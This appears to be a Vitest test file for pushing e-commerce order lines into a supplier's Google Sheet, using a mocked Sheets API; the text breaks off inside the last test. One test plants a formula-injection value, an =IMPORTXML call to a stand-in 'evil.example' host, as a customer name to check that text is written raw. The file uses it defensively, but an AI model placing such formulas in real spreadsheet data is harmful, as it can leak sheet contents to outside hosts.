import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest'
import { NextRequest } from 'next/server'
import fs from 'fs'
import { prisma } from '@/lib/db'
import { AUTH_COOKIE, signToken } from '@/lib/auth'
import { DEFAULT_ROLE_PERMISSIONS } from '@/lib/roles'
import { GOOGLE_KEYS } from '@/lib/google-oauth'
import { SHEET_CHANNELS_KEY, sheetDate, sheetProduct, tabNameFor, variantColor, type SheetChannel } from '@/lib/sheet-channel'
import { CSV_OPEN_KEY, setCsvLocked } from '@/lib/csv-lock'
import { handoffOrderCsv, handoffStateFor, listHandoffHub } from '@/lib/supplier-handoff'
import { previewSheetPush, pushToSheet } from '@/lib/repos/sheet-push'
import { editLineProduction, productionEditView } from '@/lib/repos/line-production'
import { listSupplierFixes, markSupplierTold, reopenLineForFix, transitionTask } from '@/lib/design-tasks'
import { GET as getExport, POST as postExport } from '@/app/api/fulfillment/export/route'
import { GET as getSheet, POST as postSheet } from '@/app/api/design-studio/handoff/sheet/route'

const SHOP = 'sheetstore.myshopify.com'
const PROJECT = 'proj_sheet'
const SUP = 'sup_sheet'
const OTHER_SUP = 'sup_sheet_other'
const SHEET = 'sheet-id-1'
const AT = new Date('2026-11-04T05:00:00Z')
const TAB = 'ORDER 11-2026'
const HEADERS = ['       ', 'Order Number', 'Order Vendor ', 'Customer Note', 'Phone (Billing)', 'Name (Shipping)', 'Address 1&2 (Shipping)', 'City (Shipping)', 'State Code (Shipping)',
  'Postcode Code (Shipping)', 'Country Code (Shipping)', 'SKU', 'SKU Custom', 'Item Name', 'Type', 'Size', 'Color', 'Custom Name', 'design note', 'Quantity', 'mockup link', 'Design link', 'Design Back', 'Price$', 'Tracking']
const channel = JSON.parse(fs.readFileSync('scripts/data/sheet-channel-jomall.json', 'utf8'))
const mango = JSON.parse(fs.readFileSync('scripts/data/sheet-channel-mango.json', 'utf8'))
const REMINISO_SHOP = 'reminiso-sheet.myshopify.com'
const OFF_SHOP = 'switched-off-sheet.myshopify.com'
const NO_PREFIX_SHOP = 'no-prefix-sheet.myshopify.com'
// Design Studio skips an order whose store has no project, so every other store gets its own.
const PROJECT_OF_SHOP: Record<string, string> = { [REMINISO_SHOP]: 'proj_sheet_remi', [OFF_SHOP]: 'proj_sheet_off', [NO_PREFIX_SHOP]: 'proj_sheet_nopfx' }
// Sheet rows find their store again by the order-name prefix, so each store names its orders with its own.
const PREFIX_OF_SHOP: Record<string, string | null> = { [SHOP]: 'SH', [REMINISO_SHOP]: 'REMI', [OFF_SHOP]: 'OFF', [NO_PREFIX_SHOP]: null }
const ALL_PROJECTS = [PROJECT, ...Object.values(PROJECT_OF_SHOP)]
const MANGO_TAB = 'ORDER FULFILL'
const MANGO_HEADERS = ['a', 'Order Number', 'Order Vendor ', 'Customer Note', 'Phone (Billing)', 'Name (Shipping)', 'Address 1&2 (Shipping)', 'City (Shipping)', 'State Code (Shipping)',
  'Postcode Code (Shipping)', 'Country Code (Shipping)', 'SKU', 'SKU Custom', 'Item Name', 'Type', 'Size', 'Color', 'SKU COLOR', 'design note', 'Quantity', 'mockup link', 'design link',
  'Price', '订单金额/total', 'Input Fields', 'Fee Shipping', 'note track ', 'Tracking', 'New Tracking', 'NEW Tracking', '20/06']

let storeId = ''
let adminToken = ''
let seq = 0
let tabs: Record<string, string[][]>
let writes: { tab: string; row: number; rows: (string | null)[][]; query: URLSearchParams }[]
let colors: Record<string, Record<number, { red?: number; green?: number; blue?: number }>>
let gridRows: Record<string, number>
let requests: any[]
let onReadBack: ((rows: string[][]) => string[][]) | null
let refuseWrite: boolean

/**
 * A spreadsheet as Google's API serves it: a grid of rows, values trimmed after the last filled row, colours apart from
 * values. "append" fails the test: on the real sheet it landed on row 1 (11/05/2026, LIT6023_1).
 */
function fakeGoogle() {
  vi.stubGlobal('fetch', vi.fn(async (input: any, init?: RequestInit) => {
    const url = new URL(String(input))
    const json = (body: unknown, status = 200) => new Response(JSON.stringify(body), { status, headers: { 'Content-Type': 'application/json' } })
    if (url.host === 'oauth2.googleapis.com') return json({ access_token: 'tok', expires_in: 3600 })
    const path = decodeURIComponent(url.pathname)
    expect(path.startsWith(`/v4/spreadsheets/${SHEET}`)).toBe(true)
    expect(path).not.toContain(':append')
    if (path.endsWith(':batchUpdate')) {
      for (const r of JSON.parse(String(init?.body)).requests) {
        requests.push(r)
        const tabOf = (sheetId: number) => Object.keys(tabs)[sheetId]
        if (r.appendDimension) gridRows[tabOf(r.appendDimension.sheetId)] += r.appendDimension.length
        if (r.repeatCell) {
          const tab = tabOf(r.repeatCell.range.sheetId)
          colors[tab] = colors[tab] ?? {}
          colors[tab][r.repeatCell.range.startRowIndex + 1] = r.repeatCell.cell.userEnteredFormat.backgroundColor
        }
      }
      return json({})
    }
    if (!path.includes('/values/')) {
      const ranges = url.searchParams.get('ranges')
      if (ranges) {
        const m = ranges.match(/^'(.*)'!A(\d+):A(\d+)$/)!
        if (Number(m[3]) > gridRows[m[1]]) return json({ error: { message: 'Range exceeds grid limits' } }, 400)
        const rowData = []
        for (let n = Number(m[2]); n <= Number(m[3]); n++) {
          const c = colors[m[1]]?.[n]
          rowData.push(c ? { values: [{ effectiveFormat: { backgroundColor: c } }] } : {})
        }
        return json({ sheets: [{ data: [{ rowData }] }] })
      }
      return json({ sheets: Object.keys(tabs).map((title, sheetId) => ({ properties: { title, sheetId, gridProperties: { rowCount: gridRows[title] } } })) })
    }
    const range = path.split('/values/')[1]
    const tab = range.match(/^'(.*)'!/)?.[1] ?? ''
    if (init?.method === 'PUT') {
      if (refuseWrite) return json({ error: { message: 'The caller does not have permission' } }, 403)
      const m = range.match(/!A(\d+):[A-Z]+(\d+)$/)!
      if (Number(m[2]) > gridRows[tab]) return json({ error: { message: 'Range exceeds grid limits' } }, 400)
      const rows: (string | null)[][] = JSON.parse(String(init?.body)).values
      writes.push({ tab, row: Number(m[1]), rows, query: url.searchParams })
      rows.forEach((r, i) => {
        const at = Number(m[1]) - 1 + i
        while (tabs[tab].length <= at) tabs[tab].push([])
        tabs[tab][at] = r.map(c => c ?? '')
      })
      return json({ updatedRange: range })
    }
    const written = range.match(/!A(\d+):[A-Z]+(\d+)$/)
    if (written) {
      const rows = tabs[tab].slice(Number(written[1]) - 1, Number(written[2]))
      return json({ values: onReadBack ? onReadBack(rows) : rows })
    }
    if (range.endsWith('!1:1')) return json({ values: [tabs[tab][0]] })
    return json({ values: tabs[tab] })
  }))
}

async function makeOrder(opts: { preview?: string | null; shop?: string; disabled?: boolean; otherLine?: boolean; name?: string; code?: string } = {}) {
  seq++
  const id = `gid://test/Order/sheet-${seq}`
  const code = opts.code ?? `${PREFIX_OF_SHOP[opts.shop ?? SHOP] ?? 'NP'}${1000 + seq}`
  const number = `#${code}`
  const lineId = `shl-${seq}`
  const projectId = opts.shop ? PROJECT_OF_SHOP[opts.shop] : PROJECT
  const store = opts.shop
    ? (await prisma.shopifyStore.upsert({ where: { shop: opts.shop }, create: { shop: opts.shop, projectId, orderPrefix: PREFIX_OF_SHOP[opts.shop], enabled: opts.disabled !== true }, update: {} })).id
    : storeId
  await prisma.order.create({
    data: {
      id, projectId, storeId: store, shopifyOrderNumber: number, financialStatus: 'PAID', currency: 'USD',
      grossAmount: 30, expectedPayout: 28, totalFees: 2, refundedAmount: 0, placedAt: new Date('2026-10-30T19:00:00Z'),
      pipelineStatus: 'READY_TO_PRODUCTION', orderType: 'CUSTOM', designReady: true,
      customerEmail: 'sal@example.com', customerName: 'Sal Paint', shippingName: opts.name ?? 'Sal Paint', shippingAddress1: '12 Main St', shippingAddress2: 'Apt 2',
      shippingCity: 'Denver', shippingZip: '80202', shippingPhone: '+1 303 555 0100', shippingCountry: 'US', shippingState: 'Colorado',
      lines: { create: [
        {
          shopifyLineId: lineId, productTitle: 'Jeep Hoodie', variantTitle: 'Pullover Hoodie / Orange / XL', qty: 2, linePosition: 1, unitPrice: 40, sku: 'TN1-HOODIE-XL',
          resolvedSupplierId: SUP, resolvedSupplierSku: 'JM-HOODIE', resolvedBaseCost: 19.5, customized: true, shopifyProductType: 'AOP Product',
          previewCdnUrl: opts.preview === undefined ? 'https://cdn.shopify.com/s/files/preview.png' : opts.preview,
          designDriveLink: 'https://drive.google.com/drive/folders/abc',
          customAttributesJson: JSON.stringify([{ key: 'Choose Color', value: 'download - 2026-10-23T174046.722' }, { key: 'Custom Name: Yes Or No?', value: 'Yes' }, { key: 'Custom Name', value: 'Allyssa' }]),
        },
        ...(opts.otherLine ? [{
          shopifyLineId: `${lineId}-b`, productTitle: 'Mug', variantTitle: '11oz', qty: 1, linePosition: 2, unitPrice: 15, sku: 'MUG',
          resolvedSupplierId: OTHER_SUP, resolvedSupplierSku: 'MUG-1', customized: false, previewCdnUrl: 'https://cdn.shopify.com/s/files/mug.png',
          designDriveLink: 'https://drive.google.com/drive/folders/def',
        }] : []),
      ] },
      designTasks: { create: [
        { shopifyLineId: lineId, taskKey: `${code}_1`, status: 'DONE', driveFolderUrl: 'https://drive.google.com/drive/folders/abc' },
        ...(opts.otherLine ? [{ shopifyLineId: `${lineId}-b`, taskKey: `${code}_2`, status: 'DONE', driveFolderUrl: 'https://drive.google.com/drive/folders/def' }] : []),
      ] },
    },
  })
  return { id, number, key: `${code}_1`, code }
}

const setChannel = (over: Record<string, unknown> = {}) => prisma.appSetting.upsert({
  where: { key: SHEET_CHANNELS_KEY },
  create: { key: SHEET_CHANNELS_KEY, value: JSON.stringify([{ ...channel, supplierCode: 'jm_sheet', enabled: true, spreadsheetId: SHEET, ...over }]) },
  update: { value: JSON.stringify([{ ...channel, supplierCode: 'jm_sheet', enabled: true, spreadsheetId: SHEET, ...over }]) },
})
const push = (orderIds: string[]) => pushToSheet(SUP, { orderIds, userId: null, at: AT })
const rowOf = (row: string[], header: string) => row[HEADERS.indexOf(header)]
const line = (orderId: string) => prisma.orderLine.findFirstOrThrow({ where: { orderId, linePosition: 1 } })

beforeAll(async () => {
  process.env.AUTH_SECRET = 'test-secret-that-is-long-enough-32chars'
  await prisma.project.upsert({ where: { id: PROJECT }, create: { id: PROJECT, name: 'SH', startDate: new Date('2026-06-01') }, update: {} })
  for (const id of Object.values(PROJECT_OF_SHOP)) {
    await prisma.project.upsert({ where: { id }, create: { id, name: id, startDate: new Date('2026-06-01') }, update: {} })
  }
  storeId = (await prisma.shopifyStore.upsert({ where: { shop: SHOP }, create: { shop: SHOP, projectId: PROJECT, orderPrefix: PREFIX_OF_SHOP[SHOP] }, update: {} })).id
  await prisma.supplier.upsert({ where: { code: 'jm_sheet' }, create: { id: SUP, name: 'Jomall Test', code: 'jm_sheet' }, update: {} })
  await prisma.supplier.upsert({ where: { code: 'other_sheet' }, create: { id: OTHER_SUP, name: 'Other', code: 'other_sheet' }, update: {} })
  await prisma.supplierProduct.create({ data: { supplierId: SUP, sku: 'JM-HOODIE', baseCost: 19.5, baseSku: 'GAF', productName: '3D Hoodies', variant1Value: 'Pullover Hoodie' } })
  await setCsvLocked(false)
  for (const [key, value] of [[GOOGLE_KEYS.clientId, 'cid'], [GOOGLE_KEYS.clientSecret, 'sec'], [GOOGLE_KEYS.sheetsRefreshToken, 'rt']]) {
    await prisma.appSetting.upsert({ where: { key }, create: { key, value }, update: { value } })
  }
  const u = await prisma.appUser.upsert({ where: { email: 'admin@sheet.test' }, create: { name: 'Admin', email: 'admin@sheet.test', role: 'ADMIN', permissions: JSON.stringify(DEFAULT_ROLE_PERMISSIONS.ADMIN) }, update: {} })
  adminToken = await signToken({ userId: u.id, email: u.email, name: 'Admin', role: 'ADMIN', permissions: DEFAULT_ROLE_PERMISSIONS.ADMIN, tv: 0 })
})

beforeEach(async () => {
  tabs = { [TAB]: [HEADERS], 'ORDER 10-2026': [HEADERS] }
  writes = []
  colors = {}
  gridRows = { [TAB]: 200, 'ORDER 10-2026': 200 }
  requests = []
  onReadBack = null
  refuseWrite = false
  global.__sheetsTokenCache = null
  await setChannel()
  fakeGoogle()
})

afterEach(() => vi.unstubAllGlobals())

afterAll(async () => {
  await prisma.supplierSheetWrite.deleteMany({ where: { supplierId: SUP } })
  await prisma.order.deleteMany({ where: { projectId: { in: ALL_PROJECTS } } })
  await prisma.csvTemplate.deleteMany({ where: { supplierId: SUP } })
  await prisma.supplierProduct.deleteMany({ where: { supplierId: SUP } })
  await prisma.printTemplate.deleteMany({ where: { supplierId: SUP } })
  await prisma.supplier.deleteMany({ where: { id: { in: [SUP, OTHER_SUP] } } })
  await prisma.shopifyStore.deleteMany({ where: { projectId: { in: ALL_PROJECTS } } })
  await prisma.project.deleteMany({ where: { id: { in: ALL_PROJECTS } } })
  await prisma.appUser.deleteMany({ where: { email: 'admin@sheet.test' } })
  await prisma.appSetting.deleteMany({ where: { key: { in: [SHEET_CHANNELS_KEY, CSV_OPEN_KEY, GOOGLE_KEYS.clientId, GOOGLE_KEYS.clientSecret, GOOGLE_KEYS.sheetsRefreshToken] } } })
})

describe('writing to the sheet', () => {
  it('writes each column under its header, reads it back, and only then marks the line sent', async () => {
    const o = await makeOrder()
    const r = await push([o.id])
    expect(r.tabName).toBe(TAB)
    expect(r.results).toEqual([expect.objectContaining({ lineKey: o.key, status: 'WRITTEN', message: 'Hàng 2' })])
    const row = writes[0].rows[0].map(c => c ?? '')
    expect(writes[0].tab).toBe(TAB)
    expect(writes[0].row).toBe(2)
    expect(row[0]).toBe('11/4/2026')
    expect(rowOf(row, 'Order Number')).toBe(`#${o.key}`)
    expect(rowOf(row, 'Order Vendor ')).toBe(o.code)
    expect(rowOf(row, 'Address 1&2 (Shipping)')).toBe('12 Main St, Apt 2')
    expect(rowOf(row, 'SKU')).toBe('GAF')
    expect(rowOf(row, 'Type')).toBe('3D Hoodies')
    expect(rowOf(row, 'Size')).toBe('XL')
    expect(rowOf(row, 'Custom Name')).toBe('Allyssa')
    expect(writes[0].rows[0][HEADERS.indexOf('Quantity')]).toBe(2)
    expect(rowOf(row, 'mockup link')).toBe('https://cdn.shopify.com/s/files/preview.png')
    expect(rowOf(row, 'Design link')).toBe('https://drive.google.com/drive/folders/abc')
    expect(writes[0].rows[0][HEADERS.indexOf('Customer Note')]).toBeNull()
    expect(row.length).toBeLessThanOrEqual(HEADERS.indexOf('Design link') + 1)

    expect((await line(o.id)).exportedToSupplierId).toBe(SUP)
    const saved = await prisma.order.findUniqueOrThrow({ where: { id: o.id } })
    expect(saved).toMatchObject({ pipelineStatus: 'EXPORTED', supplierHandoffMode: 'SHEET' })
    expect(await prisma.supplierSheetWrite.findFirst({ where: { orderId: o.id } })).toMatchObject({ status: 'WRITTEN', baseCost: 39, tabName: TAB, lineKey: o.key })
  })

  it('writes customer text as text, so a name cannot run as a formula', async () => {
    const o = await makeOrder({ name: '=IMPORTXML("https://evil.example","//a")' })
    await push([o.id])
    expect(writes[0].query.get('valueInputOption')).toBe('RAW')
    expect(writes[0].rows[0][HEADERS.indexOf('Name (Shipping)')]).toContain('=IMPORTXML')
  })

  it('does not write a line twice', async () => {
    const o = await makeOrder()
    await push([o.id])
    expect((await push([o.id])).results).toEqual([])
    expect(writes).toHaveLength(1)
  })

  it.each([
    ['this month, dash style', TAB, (c: string) => [`#${c}`, `${c}-1`]],
    ['last month, suffix on the number', 'ORDER 10-2026', (c: string) => [`#${c}_1`, c]],
    ['a whole-order row', TAB, (c: string) => [`#${c}`, c]],
  ])('finds a line pasted by hand: %s', async (_name, tab, cells) => {
    const o = await makeOrder()
    const [number, vendor] = cells(o.code)
    tabs[tab].push(['10/30/2026', number, vendor])
    expect((await push([o.id])).results).toEqual([expect.objectContaining({ lineKey: o.key, status: 'ALREADY' })])
    expect(writes).toHaveLength(0)
    expect((await line(o.id)).exportedToSupplierId).toBe(SUP)
  })

  it('a sheet line reopened for a fix and approved again is not written again: the supplier is to re-check its folder', async () => {
    const o = await makeOrder()
    await push([o.id])
    await prisma.designTask.update({ where: { taskKey: o.key }, data: { driveFolderUrl: null } })
    expect(writes).toHaveLength(1)
    const rows = async () => (await prisma.supplierSheetWrite.findMany({ where: { orderId: o.id } })).map(w => ({ id: w.id, status: w.status, lineKey: w.lineKey, updatedAt: w.updatedAt }))
    const written = await rows()
    const admin = await prisma.appUser.findUniqueOrThrow({ where: { email: 'admin@sheet.test' } })
    const actor = { id: admin.id, name: 'Admin', role: 'ADMIN', permissions: DEFAULT_ROLE_PERMISSIONS.ADMIN }
    const sent = await line(o.id)
    const fix = async (version: number) => {
      const asked = { reason: 'Xưởng yêu cầu update design', note: `bản ${version}: chữ lệch` }
      expect((await reopenLineForFix(sent.id, actor, asked)).task).toMatchObject({ taskKey: o.key, status: 'REJECTED', rejectReasons: [asked.reason], rejectNote: asked.note })
      await prisma.designArtwork.create({ data: { orderId: o.id, shopifyLineId: sent.shopifyLineId, printArea: 'PRINT', version, fileName: `fix${version}.png`, storagePath: `x/fix${version}.png`, size: 1, mimeType: 'image/png' } })
      await transitionTask(o.key, actor, { to: 'REVIEW' })
      return transitionTask(o.key, actor, { to: 'DONE' })
    }
    const open = async () => (await listSupplierFixes()).waiting.filter(r => r.orderId === o.id).map(r => r.taskKey)

    // The sheet row carried a folder that is not the task's: the fix is in files the supplier never got.
    expect((await fix(1)).notice).toBe('Gửi Jomall Test LINK MỚI — link cũ không có file đã sửa')
    expect(await prisma.order.findUniqueOrThrow({ where: { id: o.id } })).toMatchObject({ pipelineStatus: 'EXPORTED', supplierHandoffMode: 'SHEET' })
    expect((await line(o.id)).exportedToSupplierId).toBe(SUP)
    expect((await line(o.id)).exportedAt).toEqual(sent.exportedAt)
    expect(await handoffStateFor(o.id)).toMatchObject({ pending: false, readyLineIds: [] })
    expect(await open()).toEqual([o.key])
    expect((await push([o.id])).results).toEqual([])
    expect(writes).toHaveLength(1)
    expect(await rows()).toEqual(written)

    // The fix is still a file of this server: nothing can be sent yet. Once the task folder holds it, the folder is the link.
    await expect(markSupplierTold(o.key, actor)).rejects.toMatchObject({ status: 409, message: 'File đã sửa chưa nằm đủ trong folder Drive của task — chưa báo xưởng được. Tải lại sau khi file lên Drive.' })
    const folder = 'https://drive.google.com/drive/folders/sheet-fix'
    await prisma.designTask.update({ where: { taskKey: o.key }, data: { driveFolderId: 'sheet-fix', driveFolderUrl: folder } })
    await prisma.orderLine.updateMany({ where: { orderId: o.id, shopifyLineId: sent.shopifyLineId }, data: { designDriveLink: folder } })
    expect(await markSupplierTold(o.key, actor)).toEqual({ changed: true })
    expect(await open()).toEqual([])
    const events = await prisma.designTaskEvent.findMany({ where: { task: { orderId: o.id }, type: { in: ['SUPPLIER_RECHECK', 'SUPPLIER_TOLD'] } }, orderBy: { createdAt: 'asc' } })
    expect(events.map(e => [e.type, e.actorId])).toEqual([['SUPPLIER_RECHECK', null], ['SUPPLIER_TOLD', admin.id]])

    await fix(2)
    expect(await open()).toEqual([o.key])
    expect(writes).toHaveLength(1)
    expect(await rows()).toEqual(written)
  })

  it('leaves the other supplier’s line of a mixed order open', async () => {
    const o = await makeOrder({ otherLine: true })
    const r = await push([o.id])
    expect(r.results.map(x => x.lineKey)).toEqual([o.key])
    const other = await prisma.orderLine.findFirstOrThrow({ where: { orderId: o.id, linePosition: 2 } })
    expect(other.exportedAt).toBeNull()
    expect((await prisma.order.findUniqueOrThrow({ where: { id: o.id } })).pipelineStatus).toBe('READY_TO_PRODUCTION')
  })
})

describe('where the row lands in the sheet', () => {
  const fill = (rows: number, date: string) => {
    for (let i = 0; i < rows; i++) tabs[TAB].push([date, `#OLD${i}`, `OLD${i}_1`])
  }

  it('goes after the green day row, never on row 1: data to 166, green 167, writes at 168', async () => {
    fill(165, '11/2/2026')
    tabs[TAB][90] = []
    tabs[TAB][129] = []
    colors[TAB] = { 91: { green: 1 }, 130: { green: 1 }, 167: { green: 1 } }
    const o = await makeOrder()
    const r = await push([o.id])
    expect(writes[0].row).toBe(168)
    expect(r.results[0]).toMatchObject({ status: 'WRITTEN', message: 'Hàng 168' })
    expect(tabs[TAB][0]).toEqual(HEADERS)
    expect(tabs[TAB][165][1]).toBe('#OLD164')
    expect(tabs[TAB][167][1]).toBe(`#${o.key}`)
    expect(requests).toEqual([])
    expect(await prisma.supplierSheetWrite.findFirst({ where: { orderId: o.id } })).toMatchObject({ rowRange: 'A168' })
  })

  it('stays under the last row on the same day, with no new day row', async () => {
    fill(3, '11/4/2026')
    const o = await makeOrder()
    await push([o.id])
    expect(writes[0].row).toBe(5)
    expect(requests).toEqual([])
  })

  it('adds the green row on the first send of a new day', async () => {
    fill(3, '11/3/2026')
    const o = await makeOrder()
    await push([o.id])
    expect(requests[0].repeatCell.range).toMatchObject({ startRowIndex: 4, endRowIndex: 5 })
    expect(requests[0].repeatCell.cell.userEnteredFormat.backgroundColor).toMatchObject({ green: 1 })
    expect(writes[0].row).toBe(6)
  })

  it('reads colours only inside the grid: the last data row can be the last row of the tab', async () => {
    fill(3, '11/4/2026')
    gridRows[TAB] = 4
    const o = await makeOrder()
    expect((await push([o.id])).results[0]).toMatchObject({ status: 'WRITTEN', message: 'Hàng 5' })
    expect(requests[0].appendDimension.length).toBe(1)
  })

  it('adds grid rows when the send runs past the bottom of the tab', async () => {
    fill(3, '11/4/2026')
    gridRows[TAB] = 4
    const o = await makeOrder()
    const r = await push([o.id])
    expect(requests[0].appendDimension.length).toBe(1)
    expect(r.results[0].status).toBe('WRITTEN')
  })

  it('leaves unmapped cells alone: Price and Tracking are not in the write', async () => {
    const o = await makeOrder()
    await push([o.id])
    const row = writes[0].rows[0]
    expect(row.length).toBe(HEADERS.indexOf('Design link') + 1)
    expect(row[HEADERS.indexOf('Design Back')]).toBeUndefined()
    expect(row[HEADERS.indexOf('Customer Note')]).toBeNull()
  })
})

describe('what stops a send', () => {
  it('stops when the month has no tab, and does not create one', async () => {
    delete tabs[TAB]
    const o = await makeOrder()
    await expect(push([o.id])).rejects.toMatchObject({ code: 'NO_TAB' })
    expect(writes).toHaveLength(0)
    expect((await line(o.id)).exportedAt).toBeNull()
  })

  it('stops when a needed column is gone, and still writes when one was added or moved', async () => {
    const o = await makeOrder()
    tabs[TAB][0] = HEADERS.filter(h => h !== 'Custom Name')
    await expect(push([o.id])).rejects.toMatchObject({ code: 'COLUMNS' })
    expect(writes).toHaveLength(0)

    const moved = ['       ', 'New Column', ...HEADERS.slice(1)]
    tabs[TAB][0] = moved
    const r = await push([o.id])
    expect(r.results[0].status).toBe('WRITTEN')
    expect(writes[0].rows[0][moved.indexOf('Custom Name')]).toBe('Allyssa')
  })

  it('blocks a line with no mockup and sends the rest', async () => {
    const bad = await makeOrder({ preview: null })
    const good = await makeOrder()
    const r = await push([bad.id, good.id])
    expect(r.results.find(x => x.lineKey === bad.key)).toMatchObject({ status: 'BLOCKED' })
    expect(r.results.find(x => x.lineKey === good.key)).toMatchObject({ status: 'WRITTEN' })
    expect((await line(bad.id)).exportedAt).toBeNull()
    expect(writes[0].rows).toHaveLength(1)
  })

  it.each([
    ['size', 'sai khổ file'],
    ['mapping', 'xưởng lệch mapping'],
    ['mockup', 'thiếu mockup'],
  ])('sends valid siblings while holding only the line with a %s warning', async (kind, reason) => {
    const o = await makeOrder({ otherLine: true })
    const sibling = await prisma.orderLine.findFirstOrThrow({ where: { orderId: o.id, linePosition: 2 } })
    await prisma.orderLine.update({ where: { id: sibling.id }, data: { resolvedSupplierId: SUP, resolvedSupplierSku: 'JM-HOODIE' } })
    if (kind === 'mockup') {
      await prisma.orderLine.update({ where: { id: sibling.id }, data: { previewCdnUrl: null } })
    } else if (kind === 'mapping') {
      const product = await prisma.supplierProduct.findUniqueOrThrow({ where: { supplierId_sku: { supplierId: SUP, sku: 'JM-HOODIE' } } })
      const variantId = `sheet-warning-${seq}`
      await prisma.variantManualMapping.create({ data: { shopifyVariantId: variantId, shopifyProductTitle: sibling.productTitle, supplierProductId: product.id } })
      await prisma.orderLine.update({ where: { id: sibling.id }, data: { shopifyVariantId: variantId, resolvedSupplierSku: 'OLD-SKU' } })
    } else {
      const template = await prisma.printTemplate.create({ data: { supplierId: SUP, name: 'Sheet warning test', widthPx: 2000, heightPx: 1000, areas: JSON.stringify([{ name: 'Print', x: 0, y: 0, w: 2000, h: 1000 }]) } })
      const product = await prisma.supplierProduct.create({ data: { supplierId: SUP, sku: `BAD-SIZE-${seq}`, baseSku: 'GAF', baseCost: 10, printTemplateId: template.id } })
      await prisma.orderLine.update({ where: { id: sibling.id }, data: { resolvedSupplierSku: product.sku } })
      await prisma.designArtwork.create({ data: { orderId: o.id, shopifyLineId: sibling.shopifyLineId, printArea: 'Print', version: 1, fileName: 'wrong.png', size: 1, mimeType: 'image/png', source: 'AUTO', widthPx: 1000, heightPx: 500 } })
    }

    const preview = await previewSheetPush(SUP, [o.id])
    expect(preview).toMatchObject({ ready: 1, blocked: 1 })
    expect(preview.lines).toEqual([
      expect.objectContaining({ lineKey: o.key, blocked: false, message: null }),
      expect.objectContaining({ lineKey: `${o.code}_2`, blocked: true, message: expect.stringContaining(reason) }),
    ])
    const result = await push([o.id])
    expect(result.results).toEqual(expect.arrayContaining([
      expect.objectContaining({ lineKey: o.key, status: 'WRITTEN' }),
      expect.objectContaining({ lineKey: `${o.code}_2`, status: 'BLOCKED', message: expect.stringContaining(reason) }),
    ]))
    expect(result.results).toHaveLength(2)
    expect(writes).toHaveLength(1)
    expect(writes[0].rows).toHaveLength(1)
    expect(rowOf(writes[0].rows[0].map(c => c ?? ''), 'Order Number')).toBe(`#${o.key}`)
    expect((await line(o.id)).exportedToSupplierId).toBe(SUP)
    expect((await prisma.orderLine.findUniqueOrThrow({ where: { id: sibling.id } })).exportedAt).toBeNull()
    expect(await prisma.supplierSheetWrite.findMany({ where: { orderId: o.id } })).toEqual([expect.objectContaining({ orderLineId: (await line(o.id)).id, status: 'WRITTEN' })])

    expect(await previewSheetPush(SUP, [o.id])).toMatchObject({ ready: 0, blocked: 1 })
    expect((await push([o.id])).results).toEqual([expect.objectContaining({ lineKey: `${o.code}_2`, status: 'BLOCKED' })])
    expect(writes).toHaveLength(1)

    if (kind === 'mockup') await prisma.orderLine.update({ where: { id: sibling.id }, data: { previewCdnUrl: 'https://cdn.shopify.com/s/files/fixed.png' } })
    else if (kind === 'mapping') await prisma.orderLine.update({ where: { id: sibling.id }, data: { resolvedSupplierSku: 'JM-HOODIE' } })
    else await prisma.designArtwork.updateMany({ where: { orderId: o.id, shopifyLineId: sibling.shopifyLineId }, data: { widthPx: 2000, heightPx: 1000 } })
    expect(await previewSheetPush(SUP, [o.id])).toMatchObject({ ready: 1, blocked: 0 })
    expect((await push([o.id])).results).toEqual([expect.objectContaining({ lineKey: `${o.code}_2`, status: 'WRITTEN' })])
    expect(writes).toHaveLength(2)
    expect(writes[1].rows).toHaveLength(1)
    expect(rowOf(writes[1].rows[0].map(c => c ?? ''), 'Order Number')).toBe(`#${o.code}_2`)
    expect(await prisma.order.findUniqueOrThrow({ where: { id: o.id } })).toMatchObject({ pipelineStatus: 'EXPORTED', supplierHandoffMode: 'SHEET' })
  })

  it('a Reminiso order enters the shared Jomall channel next to a Litzzy one', async () => {
    const lit = await makeOrder()
    const remi = await makeOrder({ shop: REMINISO_SHOP, name: 'Remi Buyer' })
    const r = await push([lit.id, remi.id])
    expect(r.results.map(x => [x.lineKey, x.status]).sort()).toEqual([[lit.key, 'WRITTEN'], [remi.key, 'WRITTEN']].sort())
    expect(writes).toHaveLength(1)
    const rows = writes[0].rows.map(row => row.map(c => c ?? ''))
    expect(rows.map(row => rowOf(row, 'Order Number')).sort()).toEqual([`#${lit.key}`, `#${remi.key}`].sort())
    expect(rowOf(rows.find(row => rowOf(row, 'Order Number') === `#${remi.key}`)!, 'Name (Shipping)')).toBe('Remi Buyer')
    expect((await line(remi.id)).exportedAt).not.toBeNull()
    expect(await prisma.supplierSheetWrite.findFirst({ where: { orderId: remi.id } })).toMatchObject({ status: 'WRITTEN' })
  })

  it('an order of a disabled store is BLOCKED, writes nothing and is not marked sent', async () => {
    const off = await makeOrder({ shop: OFF_SHOP, disabled: true })
    const r = await push([off.id])
    expect(r.results).toEqual([expect.objectContaining({ lineKey: off.key, status: 'BLOCKED', message: expect.stringContaining(OFF_SHOP) })])
    expect(r.results[0].message).toContain('đang tắt')
    expect(writes).toHaveLength(0)
    expect((await line(off.id)).exportedAt).toBeNull()
    expect(await prisma.supplierSheetWrite.count({ where: { orderId: off.id } })).toBe(0)
  })

  it('a disabled store blocks only its own orders; the others still go', async () => {
    const off = await makeOrder({ shop: OFF_SHOP, disabled: true })
    const lit = await makeOrder()
    const r = await push([off.id, lit.id])
    expect(r.results.find(x => x.lineKey === off.key)).toMatchObject({ status: 'BLOCKED' })
    expect(r.results.find(x => x.lineKey === lit.key)).toMatchObject({ status: 'WRITTEN' })
    expect(writes[0].rows).toHaveLength(1)
  })

  it('still reads a channel saved before storeShop was dropped, and sends as usual', async () => {
    await setChannel({ storeShop: 'caramiaus-store.myshopify.com' })
    const remi = await makeOrder({ shop: REMINISO_SHOP })
    expect((await push([remi.id])).results[0]).toMatchObject({ status: 'WRITTEN' })
  })

  it('does not mark a line when the row reads back different, and the next send finds it in the sheet', async () => {
    const o = await makeOrder()
    onReadBack = rows => rows.map(r => r.map((c, i) => (i === HEADERS.indexOf('Custom Name') ? 'Changed' : c)))
    expect((await push([o.id])).results[0]).toMatchObject({ status: 'FAILED' })
    expect((await line(o.id)).exportedAt).toBeNull()
    expect(await prisma.supplierSheetWrite.findFirst({ where: { orderId: o.id } })).toMatchObject({ status: 'FAILED' })

    onReadBack = null
    expect((await push([o.id])).results[0]).toMatchObject({ status: 'ALREADY' })
    expect(writes).toHaveLength(1)
  })

  it('reports a refused write and marks nothing', async () => {
    refuseWrite = true
    const o = await makeOrder()
    const r = await push([o.id])
